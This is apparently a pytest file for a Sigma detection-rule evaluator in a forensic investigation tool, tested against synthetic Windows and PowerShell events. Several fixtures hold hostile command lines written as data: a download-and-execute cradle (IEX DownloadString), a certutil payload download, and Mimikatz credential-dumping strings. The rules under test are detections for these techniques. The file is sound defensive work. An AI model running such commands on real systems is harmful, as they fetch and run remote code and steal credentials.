"""Evaluador Sigma y herramienta sigma.evaluate (H3-11), con eventos sintéticos."""

from datetime import UTC, datetime

import pytest

from vigil_investigate.domain.events import Event, OcsfClass, TzSource
from vigil_investigate.tools.sigma import (
    RULES_DIR,
    UPSTREAM_COMMIT,
    _windash,
    load_rules,
    parse_rule,
)
from vigil_investigate.tools.sigma.evaluate import SigmaIn, curated_rules, evaluate

T0 = datetime(2026, 12, 8, 12, tzinfo=UTC)
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"


def _proc(image=PS, cmd="", n=1, **attrs):
    return Event(
        id=n, investigation_id="INC-1", artifact_id="ART-1", source_ref=f"record:{n}",
        time_utc=T0, time_original="x", tz_source=TzSource.EXPLICIT,
        class_uid=OcsfClass.PROCESS_ACTIVITY, activity_id=1, host="ws01", user="CORP\\ana",
        process=image, attributes={"event_id": 1, "command_line": cmd, **attrs},
        parser="sysmon@1", raw="<Event/>",
    )  # fmt: skip


def _script(text, n=50):
    return Event(
        id=n, investigation_id="INC-1", artifact_id="ART-2", source_ref=f"record:{n}",
        time_utc=T0, time_original="x", tz_source=TzSource.EXPLICIT,
        class_uid=OcsfClass.SCRIPT_ACTIVITY, activity_id=1, host="ws01",
        attributes={"event_id": 4104, "script_block_text": text},
        parser="powershell@1", raw="<Event/>",
    )  # fmt: skip


def _rule(detection: str, category="process_creation") -> object:
    return parse_rule(
        f"title: t\nid: r-1\nauthor: Ana\nlogsource:\n  product: windows\n  category: {category}\n"
        f"detection:\n{detection}"
    )


def by_file():
    return {r.file: r for r in curated_rules()}


# --- Semántica de Sigma ---


def test_modifiers_wildcards_and_case():
    rule = _rule(
        "  sel:\n    Image|endswith: '\\\\POWERSHELL.EXE'\n"
        "    CommandLine|contains|all: ['-nop', 'hidden']\n"
        "  glob:\n    CommandLine: '*Get-?tem*'\n"
        "  condition: sel or glob\n"
    )
    assert rule.matches(_proc(cmd="powershell -NoP -w HIDDEN"))  # -nop dentro de -NoP
    assert not rule.matches(_proc(cmd="powershell -nop"))  # all: falta hidden
    assert rule.matches(_proc(image="C:\\x.exe", cmd="get-item foo"))
    assert not rule.matches(_script("powershell -nop hidden"))  # otra categoría


def test_conditions_with_quantifiers_and_not():
    rule = _rule(
        "  selection_a:\n    CommandLine|contains: alpha\n"
        "  selection_b:\n    CommandLine|contains: beta\n"
        "  filter_x:\n    User: 'CORP\\ana'\n"
        "  condition: (1 of selection_* and not filter_x) or all of selection_*\n"
    )
    assert not rule.matches(_proc(cmd="alpha"))  # filtrado por el usuario
    assert rule.matches(_proc(cmd="alpha beta"))  # all of selection_*
    assert _rule("  s:\n    Image|startswith: 'C:\\x'\n  condition: 1 of them\n").matches(
        _proc(image="C:\\x.exe")
    )


def test_list_of_maps_is_or_and_null_means_missing():
    rule = _rule(
        "  sel:\n    - Image|endswith: '\\certutil.exe'\n    - OriginalFileName: CertUtil.exe\n"
        "  empty:\n    ParentImage: null\n"
        "  condition: sel and empty\n"
    )
    assert rule.matches(_proc(image="C:\\renamed.exe", original_file_name="certutil.exe"))
    assert not rule.matches(_proc(image="C:\\certutil.exe", parent_image="C:\\x.exe"))


def test_windash_variants():
    assert _windash(" -all") == [" -all", " /all", " \u2013all", " \u2014all", " \u2015all"]
    assert _windash("a-b") == ["a-b"]  # un guion dentro de una palabra no cambia


@pytest.mark.parametrize(
    ("detection", "message"),
    [
        ("  sel:\n    CommandLine|base64offset|contains: x\n  condition: sel\n", "modificador"),
        ("  sel:\n    Hashes|contains: x\n  condition: sel\n", "campo sin correspondencia"),
        ("  keywords:\n    - mimikatz\n  condition: keywords\n", "palabras clave"),
        ("  sel:\n    Image: x\n  condition: sel | count() > 5\n", "agregaciones"),
        ("  sel:\n    Image: x\n  condition: sel and missing\n", "selección desconocida"),
        ("  sel:\n    Image: x\n  condition: 1 of other*\n", "ninguna selección"),
    ],
)
def test_unsupported_rules_are_rejected(detection, message):
    with pytest.raises(ValueError, match=message):
        _rule(detection)


def test_unsupported_logsource_is_rejected():
    with pytest.raises(ValueError, match="logsource"):
        _rule("  sel:\n    Image: x\n  condition: sel\n", category="dns_query")


# --- Conjunto curado ---


def test_curated_rules_load_with_author_and_link():
    rules = load_rules()
    assert len(rules) == len(list(RULES_DIR.glob("*.yml"))) == 7
    for r in rules:
        assert r.author and r.author != "desconocido"
        assert r.url.startswith(f"https://github.com/SigmaHQ/sigma/blob/{UPSTREAM_COMMIT}/rules/")
        assert r.url.endswith(r.file)
        assert r.attribution()["license"] == "DRL-1.1"
    assert (
        (RULES_DIR / "LICENSE-DRL-1.1.md")
        .read_text("utf-8")
        .startswith("# Detection Rule License (DRL) 1.1")
    )
    readme = (RULES_DIR / "README.md").read_text("utf-8")
    assert all(r.file in readme for r in rules)


@pytest.mark.parametrize(
    ("file", "hit", "miss"),
    [
        ("proc_creation_win_powershell_base64_encoded_cmd.yml",
         _proc(cmd="powershell.exe -enc SQBFAFgAIAAoA"),
         _proc(cmd="powershell.exe -enc SQBFAFgA -ExecutionPolicy remotesigned x")),
        ("proc_creation_win_powershell_download_iex.yml",
         _proc(cmd="powershell IEX (New-Object Net.WebClient).DownloadString('http://x')"),
         _proc(cmd="powershell Invoke-WebRequest http://x -OutFile a.txt")),
        ("proc_creation_win_certutil_download.yml",
         _proc(image="C:\\Windows\\System32\\certutil.exe",
               cmd="certutil -urlcache -f http://203.0.113.7/a.exe a.exe"),
         _proc(image="C:\\Windows\\System32\\certutil.exe", cmd="certutil -hashfile a.exe")),
        ("proc_creation_win_whoami_all_execution.yml",
         _proc(image="C:\\Windows\\System32\\whoami.exe", cmd="whoami /all"),
         _proc(image="C:\\Windows\\System32\\whoami.exe", cmd="whoami /groups")),
        ("posh_ps_susp_download.yml",
         _script("$c = New-Object System.Net.WebClient; $c.DownloadFile('http://x', 'a')"),
         _script("$c = New-Object System.Net.WebClient")),
        ("posh_ps_malicious_keywords.yml", _script("Invoke-Mimikatz -DumpCreds"),
         _script("Get-Process")),
        ("posh_ps_potential_invoke_mimikatz.yml", _script("x sekurlsa::logonpasswords"),
         _script("DumpCreds only")),
    ],
)  # fmt: skip
def test_each_curated_rule(file, hit, miss):
    rule = by_file()[file]
    assert rule.matches(hit) and not rule.matches(miss)


# --- Herramienta ---


class _Ctx:
    case_id = "INC-1"

    def __init__(self, events):
        self.events, self.calls = events, []

    def scan_events(self, classes, cursor, limit):
        self.calls.append((classes, cursor))
        found = [e for e in self.events if e.class_uid in classes]
        return found, None


def test_tool_reports_matches_with_author():
    ctx = _Ctx([_proc(cmd="powershell.exe -enc SQBFAFgA", n=1), _proc(cmd="notepad", n=2)])
    out = evaluate(SigmaIn(), ctx)
    assert out.status == "ok" and out.data.events_scanned == 2
    (m,) = out.data.matches
    assert m.title == "Suspicious Encoded PowerShell Command Line" and m.license == "DRL-1.1"
    assert m.author.startswith("Florian Roth") and m.source_ref == "record:1"
    (summary,) = out.summary["matches"]
    assert summary["author"] == m.author and summary["events"] == ["ART-1:record:1"]
    # Sin bloques de PowerShell, las reglas ps_script no tienen datos: se declara.
    assert out.limitations == [
        "No hay eventos de bloques de script de PowerShell (4104) en el caso: "
        + "3 reglas Sigma no tuvieron datos que evaluar"
    ]
    assert ctx.calls[0][0] == {OcsfClass.PROCESS_ACTIVITY, OcsfClass.SCRIPT_ACTIVITY}


def test_tool_filters_rules():
    mimikatz = by_file()["posh_ps_potential_invoke_mimikatz.yml"]
    out = evaluate(SigmaIn(rule_ids=[mimikatz.id]), _Ctx([_script("sekurlsa::logonpasswords")]))
    assert [r.id for r in out.data.rules] == [mimikatz.id] and len(out.data.matches) == 1
    assert out.limitations == []
    bad = evaluate(SigmaIn(rule_ids=["no-existe"]), _Ctx([]))
    assert bad.status == "error" and "no-existe" in bad.limitations[0]


# --- Con PostgreSQL ---


def test_sigma_evaluate_end_to_end(conn, tmp_path):
    from vigil_investigate.app.cases import add_artifact, run_tool
    from vigil_investigate.core.ingest import ingest
    from vigil_investigate.evidence.store import ArtifactStore

    ns = "http://schemas.microsoft.com/win/2004/08/events/event"
    xml = (
        f'<Event xmlns="{ns}"><System><Provider Name="Microsoft-Windows-Sysmon"/>'
        "<EventID>1</EventID><EventRecordID>7</EventRecordID>"
        '<TimeCreated SystemTime="2026-12-08T12:00:00Z"/><Computer>ws01</Computer></System>'
        f'<EventData><Data Name="Image">{PS}</Data>'
        '<Data Name="CommandLine">powershell.exe -enc SQBFAFgAIAAoA</Data></EventData></Event>'
    )
    store = ArtifactStore(tmp_path / "store")
    src = tmp_path / "sysmon.xml"
    src.write_text(xml, "utf-8")
    art = add_artifact(conn, store, "INC-TEST-1", src)
    assert ingest(conn, store, "INC-TEST-1", art.id, "sysmon")["count"] == 1

    result = run_tool(conn, store, "INC-TEST-1", "sigma.evaluate", {})
    assert result.status == "ok" and len(result.evidence_ids) == 1
    (match,) = result.summary["matches"]
    assert match["rule"] == "Suspicious Encoded PowerShell Command Line"
    assert match["author"].startswith("Florian Roth") and match["events"] == [f"{art.id}:record:7"]
